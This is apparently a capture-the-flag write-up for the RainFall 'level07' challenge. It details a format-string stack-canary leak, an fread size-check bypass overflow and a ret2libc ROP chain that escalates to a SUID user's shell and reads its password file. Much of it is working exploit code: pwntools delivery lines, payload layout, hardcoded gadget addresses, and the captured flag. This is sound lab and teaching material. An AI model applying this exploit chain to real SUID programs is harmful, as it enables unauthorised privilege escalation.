# RainFall level07 — `sprawl` (format-string canary leak + fread BOF + ret2libc)

- **Goal**: As `level07`, obtain `/home/flag07/.pass` (uid 1024).
- **Flag**: `s3cgzrg5q78t6xx73ljvm3m2zfwk02ix`
- **Two vulnerabilities**: format string in `Route tag` (canary leak) + **fread size-check bypass** overflow in `Transmit`.
- **Technique**: leak canary → fread BOF → ret2libc (`setreuid(1024,1024)` → `system("/bin/sh")`).

---

## 1. Protections

| Protection | State | Response |
| --- | --- | --- |
| Stack Canary | Enabled | leak, then re-insert the original during overflow |
| NX | Enabled | ret2libc |
| ASLR | Disabled | libc base `0x7ffff7c00000` fixed |
| SUID | flag07 | `setreuid(1024,1024)` to escalate |

Three input stages: `Route tag:` (format) → `Header (hex):` (a,b) → `Transmit:` (fread BOF).

---

## 2. The Two Vulnerabilities

**A. Format string (canary leak)** — `Route tag` input reaches `printf` with no format specifier.
```python
p.stdin.write(b"%23$p\n")   # 23rd arg = stack canary (low byte 00)
```

**B. fread size-check bypass** — the check is of the form `a * b <= 0x40`.
```python
# header: a=0x100(256), b=0  ->  a*b = 0 <= 0x40 (pass), actual fread length = a = 256
p.stdin.write(b"deadbeef 0100 0000\n")
```
256 bytes into a 256-byte buffer, overwriting canary·rbp·return address.

**Stack layout** (confirmed via gdb):
```
buf[0..71]   | 72 bytes padding
buf[72..79]  | saved canary (8)
buf[80..87]  | saved rbp (8)
buf[88..]    | return address -> ROP chain
```

### Stack diagram — frame of `Transmit` after the fread overflow (256B into a 256B buf)

```
 high addr ┌────────────────────────┐
           │ ROP chain               │ ◄── (align) setreuid(1024,1024); system("/bin/sh")
  off 88   ├────────────────────────┤ ◄── return address
  off 80   │ saved RBP      (8)       │ ◄── b"B"*8
  off 72   │ stack canary   (8)       │ ◄── p64(canary)   ← leaked via printf %23$p
           ├────────────────────────┤
  off 0    │ buf  padding   (72)      │ ◄── b"A"*72    fread() ▲
 low addr  └────────────────────────┘

payload = (b"A"*72 + p64(canary) + b"B"*8 + rop).ljust(0x100, b"C")   # exactly 256 bytes
```

The read length is forced to 256: the check is `a*b <= 0x40`, so sending `b = 0`
passes it while the real `fread` count is `a = 0x100`.

---

## 3. ROP Chain

```
setreuid(1024, 1024) ; system("/bin/sh")
```
```
payload = "A"*72 + p64(canary) + "B"*8 + ROP_CHAIN
ROP = [align ret]*n + pop_rdi;1024; pop_rsi;1024; setreuid; pop_rdi;&"/bin/sh"; system
```
Addresses **hardcoded** (ASLR off, same libc as level03–10): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`. (Originally found via `nm -D` + executable-segment byte search — see ① below.)

---

## 4. Key Implementation Points (debugging conclusions)

### ① Gadgets must come from an executable segment (the real bug)
libc loads as several segments:
```
7ffff7c00000-7ffff7c28000 r--p    <- non-executable
7ffff7c28000-7ffff7db1000 r-xp    <- .text (executable)
```
A whole-file byte search finds `\x5f\xc3` before `0x28000` (in r--p) first → returns a **non-executable address** → SIGSEGV on the first jump.
**Fix**: parse ELF program headers and only accept gadgets inside an **executable `PT_LOAD` (PF_X) segment**.
```python
# PT_LOAD(type==1) and PF_X(flags&1) segment only
# vaddr = base + p_vaddr + (file_offset - p_offset)
```
Check: `POP_RDI=0x7ffff7d0f84b POP_RSI=0x7ffff7d10b3d` (both in .text).

### ② Alignment ret count is not always 1
`system`→`do_system`'s `movaps` requires `RSP%16==0`. The count depends on the live stack.
```python
ALIGNS = [1, 0, 2]   # try alignment-ret counts in order; accept when ===DONE=== appears
# actual success: 0  (no alignment ret needed)
```

### ③ Delivery — pwntools + SSH, single-shot
```python
io.recvuntil(b'Route tag:');  io.sendline(b'%23$p')            # leak canary
io.recvuntil(b'Routing via'); canary = int(re.search(rb'0x[0-9a-fA-F]+', io.recvline()).group(), 16)
io.recvuntil(b'Header');      io.sendline(b'deadbeef %04x 0000' % 0x100)   # word1=256, word2=0
io.recvuntil(b'Transmit');    io.send((b'A'*72 + p64(canary) + b'B'*8 + rop).ljust(0x100, b'C'))
io.sendline(b'cat /home/flag07/.pass; exit')
```
- `recvuntil` on each prompt keeps the protocol stages in sync (no PTY/stdio read-ahead issues).
- The body must be sent **after** the `Transmit` prompt so `fread` reads exactly it.

---

## 5. Full attack chain

```
%23$p                     leak: stack canary
deadbeef 0100 0000        header: a=256, b=0 (size-check bypass)
A*72 + canary + B*8 + ROP 256B fread overflow
setreuid(1024,1024)       escalate real uid
system("/bin/sh")         flag07 shell
cat /home/flag07/.pass
```

**Result:**
```
uid=1024(flag07) gid=1010(level07) ...
s3cgzrg5q78t6xx73ljvm3m2zfwk02ix
```

---

## 6. Likely Q&A

- **fread bypass?** → With `a*b<=0x40`, setting `b=0` passes while the actual read length is `a=256`.
- **Why the SIGSEGV (real cause)?** → A gadget pointed into a non-executable (r--p) segment → select .text gadgets via PT_LOAD/PF_X parsing.
- **Alignment ret count?** → Depends on the live stack → auto-try `[1,0,2]` (here 0).
- **Worked in gdb but failed live?** → gdb injects env vars, changing stack address/alignment.

## References
- nm: https://man7.org/linux/man-pages/man1/nm.1.html
- Stack Alignment: https://ir0nstone.gitbook.io/notes/binexp/stack/return-oriented-programming/stack-alignment
- ELF Program Headers: https://man7.org/linux/man-pages/man5/elf.5.html

> **Fact-check**: canary position (`%23$p`), offsets (72/88), libc offsets, flag07 uid (1024) — measured on this machine (ASLR off, glibc 2.39).
